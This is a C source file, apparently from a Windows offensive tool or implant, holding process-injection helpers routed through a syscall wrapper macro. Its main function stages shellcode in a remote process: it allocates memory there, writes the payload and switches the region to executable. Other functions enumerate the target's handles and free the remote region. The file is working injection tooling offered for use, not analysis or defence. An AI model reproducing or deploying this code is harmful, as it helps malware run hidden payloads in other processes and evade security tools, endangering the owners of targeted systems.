#include "InjectUtil.h"
#include "Common.h"
#include "Globals.h"
#include "Memory.h"
#include "NativeUtils.h"
#include "Syscalls.h"

VOID InjectZeroMemory(PVOID ptr, SIZE_T size) {
    volatile BYTE* p = (volatile BYTE*)ptr;
    for (SIZE_T i = 0; i < size; i++) {
        p[i] = 0;
    }
}

/** @brief 判断查询类 NTSTATUS 是否表示缓冲区不足 */
static bool IsBufferTooSmallStatus(NTSTATUS status) {
    return status == STATUS_INFO_LENGTH_MISMATCH ||
           status == STATUS_BUFFER_TOO_SMALL ||
           status == STATUS_BUFFER_OVERFLOW;
}

PBYTE InjectQueryProcessHandleSnapshot(HANDLE hProcess, ULONG* outSize) {
    if (!hProcess || !outSize) {
        return NULL;
    }

    *outSize = 0;
    ULONG bufSize = 0x10000;
    PBYTE buf = (PBYTE)MemAlloc(bufSize);
    if (!buf) {
        return NULL;
    }

    for (DWORD attempt = 0; attempt < 8; attempt++) {
        ULONG    retLen = 0;
        NTSTATUS status = CHARON_NT(NtQueryInformationProcess)(
            hProcess,
            ProcessHandleInformation,
            buf,
            bufSize,
            &retLen);
        if (NT_SUCCESS(status)) {
            *outSize = (retLen > 0 && retLen <= bufSize) ? retLen : bufSize;
            return buf;
        }
        if (!IsBufferTooSmallStatus(status)) {
            break;
        }

        MemFree((PVOID*)&buf);
        bufSize = (retLen > bufSize) ? (retLen + 0x4000) : (bufSize * 2);
        buf = (PBYTE)MemAlloc(bufSize);
        if (!buf) {
            return NULL;
        }
    }

    MemFree((PVOID*)&buf);
    return NULL;
}

VOID InjectFreeRemoteRegion(HANDLE hProcess, PVOID remoteAddr) {
    if (hProcess && remoteAddr) {
        PVOID  addr = remoteAddr;
        SIZE_T freeSize = 0;
        CHARON_NT(NtFreeVirtualMemory)(hProcess, &addr, &freeSize, MEM_RELEASE);
    }
}

PVOID InjectStageRemotePayload(HANDLE hProcess, const ShellCode* sc) {
    if (!hProcess || !sc || !sc->code || !sc->len) {
        return NULL;
    }

    PVOID  regionAddress = NULL;
    SIZE_T regionSize = sc->len;

    if (!NT_SUCCESS(CHARON_NT(NtAllocateVirtualMemory)(
            hProcess,
            &regionAddress,
            0,
            &regionSize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE))) {
        return NULL;
    }

    ULONG oldProtect = 0;
    if (NT_SUCCESS(CHARON_NT(NtWriteVirtualMemory)(hProcess, regionAddress, sc->code, sc->len, NULL)) &&
        NT_SUCCESS(CHARON_NT(NtProtectVirtualMemory)(
            hProcess, &regionAddress, &regionSize, PAGE_EXECUTE_READ, &oldProtect))) {
        return regionAddress;
    }

    InjectFreeRemoteRegion(hProcess, regionAddress);
    return NULL;
}
